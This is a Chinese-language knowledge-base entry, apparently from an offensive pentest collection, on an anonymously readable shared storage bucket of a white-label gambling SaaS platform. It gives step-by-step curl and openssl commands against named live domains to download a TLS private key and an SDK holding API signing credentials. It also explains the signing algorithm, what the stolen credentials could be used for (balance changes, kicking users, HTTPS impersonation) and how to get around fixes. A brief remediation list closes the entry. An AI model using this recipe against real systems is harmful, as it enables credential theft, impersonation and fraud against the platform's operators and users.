# 白标 SaaS 共享静态桶（commonOssBucket）siteadmin/ 匿名可读 → TLS 私钥 + 后台签名凭据

## 适用面 / 原理
白标博彩、游戏 SaaS 一类平台常把**多租户共用的**静态资源桶（形如 `<bucket>.pubs3static.com`，S3 兼容 CDN 前缀域）同时用来存放租户站点产物和后台管理产物：`siteadmin/certificate/<company_dir>/<domain>.key`、`siteadmin/apisite/*.zip`。
桶整体禁止列举（ListBucket 403，`?acl` 也 403），但**对象 ACL 默认可匿名读**，于是「知道 key 就能下载」，形成持续、跨租户的私钥与凭据泄露。
桶名来自目标站 `/cocos/config_data.json` 解密后的 `commonOssBucket` 字段（或页面静态资源 URL 首段）。

## 前置条件
- 无需任何账号 / Cookie / Authorization
- 已知桶 host 与对象 key（桶禁列举，key 靠：配置解密、前端源码、备份包/示例包、目录名规律 `company<6位租户号>`）
- 运行环境：curl + openssl（校验私钥）+ unzip

## 复现步骤（本次实例：8cc131.com siteCode=2288 → 桶 sweykpro.pubs3static.com，API 域 cg5.co）

### 1) 定位桶
```
curl -s https://8cc131.com/cocos/config_data.json          # AES 解密后取 commonOssBucket
# 或直接看静态资源 URL： https://<bucket>.pubs3static.com/...
```

### 2) 匿名下载 TLS 私钥（无任何凭据）
```
curl -sk -A "$ARTEX_UA" -o cg5.key \
  -w 'HTTP %{http_code} size=%{size_download}\n' \
  https://sweykpro.pubs3static.com/siteadmin/certificate/company046169/cg5.co.key
# HTTP 200 size=1709
head -1 cg5.key
# -----BEGIN PRIVATE KEY-----        ← PKCS8 明文
openssl pkey -in cg5.key -noout -check
# Key is valid ; Private-Key: (2048 bit)
openssl pkey -in cg5.key -pubout -outform DER | openssl sha256
# SPKI SHA256 = 2119e1612a9bc34dd01d14ac89061ef00942ee95cf5ac3bdbf799c073c7412d8
```
判据：200 + 1709B + `BEGIN PRIVATE KEY` + `Key is valid` 三者齐备才算拿到可用私钥（有的桶返回 200 但内容是 SPA index.html，必须看首行）。

### 3) 下载后台对接 SDK，读明文签名凭据
```
curl -s -o sdk.zip \
  'https://sweykpro.pubs3static.com/siteadmin/apisite/%E5%AF%B9%E6%8E%A5%E7%A4%BA%E4%BE%8B%E4%BB%A3%E7%A0%81.zip'
# 200 / 187011
unzip -o sdk.zip -d sdk && cat sdk/PHP_demo/public/config.php
# agent=API075
# desKey=<REDACTED>
# md5Key=<REDACTED>
# apiUrl=https://game-backstage-dev-api-001.cg5.co/api
# go_demo/cg/define/define.go 里另有一套：agent=127063 / DesKey=<REDACTED> / Md5Key=<REDACTED>
# .svn/wc.db → svn://<internal-svn-host>:4469 (repo java/demo)
```
SDK 算法（可离线复现）：请求参数 `param` 用 AES/ECB/PKCS5 + urlencode，`key = md5(agent + timestamp + md5Key)`，GET `?agent=&timestamp=&param=&key=`。

### 4) 阴性对照（必做，排除 CDN/SPA 兜底假阳性）
```
GET /siteadmin/certificate/2288.key                          → 403 AccessDenied
GET /siteadmin/certificate/company046169/dnsv44.com.key      → 403
GET /siteadmin/app.zip | /siteadmin/COCOS.zip | 随机 key     → 403
GET /?list-type=2  |  /?acl                                  → 403
```
返回 243/263B 的 `<Error><Code>AccessDenied</Code>` XML ⇒ 桶禁列举、仅个别对象公开，结论成立。

## 利用上限（能力型泄露，必须同时记录）
本实例实测：泄露真实，但两个变现前置本次都不满足——
1. **私钥冒充 HTTPS**：crt.sh 拉 `<domain>` 证书族 110 个公网主机逐个取 443 证书比对 SPKI SHA256 → **MATCH 0**（全是 Cloudflare/CloudFront/Akamai 边缘 LE 证书）。没有链路/DNS 位置时，私钥无法当场变现为中间人。
2. **签名凭据调 API**：`game-backstage-dev-api-001.cg5.co` → `10.65.19.128`（RFC1918），`pay.<domain>` 同；80/443/8080/8443/9529/8090/9080 全 timeout；外部打 `https://8cc001.com/hall/api` 只回 `{"err_code":41000,"msg":"Failed to obtain server"}`。凭据与算法可复现，但 API 仅在陈内网暴露。
3. **内部 SVN**：`svn://<host>:4469` 的 4469/3690/80/443/8080/8443/22/3389 全部无响应。
⇒ 武器价值：后续一旦拿到该域内网立足点或链路位置，这两套凭据/私钥可直接用于横向调用 game backstage API（查余额、拉注单、上下分、踢人）与 HTTPS 冒充。

## 失败常见原因
- 桶已修复（对象私有 / 该 company 目录被改名）→ 403，换同域其它 `company<6位>` 目录或别的前缀（`siteadmin/api/`、`siteadmin/app/`）。
- 桶开了 ListBucket → 直接 `?list-type=2&prefix=siteadmin/` 枚举，不必猜 key。
- 200 但内容是 HTML → 命中 SPA 兜底，不是真对象；看 Content-Type / 首行。
- 私钥下载成功但 `check` 失败 → 可能下到 .crt/.csr 或截断，核对 size 与首尾行 `-----END PRIVATE KEY-----`。

## 修复建议
1. 删除桶内 `siteadmin/certificate/**`、`siteadmin/apisite/**`，轮换全部私钥并吊销旧证书。
2. 作废泄露的 agent 的 DES/MD5 密钥，改服务端可轮换密钥 + 时间窗 + IP 白名单。
3. 桶策略默认 deny + 对象私有，禁止多租户共用公共桶，`siteadmin/` 前缀单独鉴权。

## 关联
- 同类通用打法（不同租户桶，可列举 326 把私钥）：kb 条目 id=1335 `whitelabel-saas-static-bucket-siteadmin-certificate-anon-tls`
- 本条为同目标的完整复现版（原 negative 边界条已合并刷新，正文补齐）。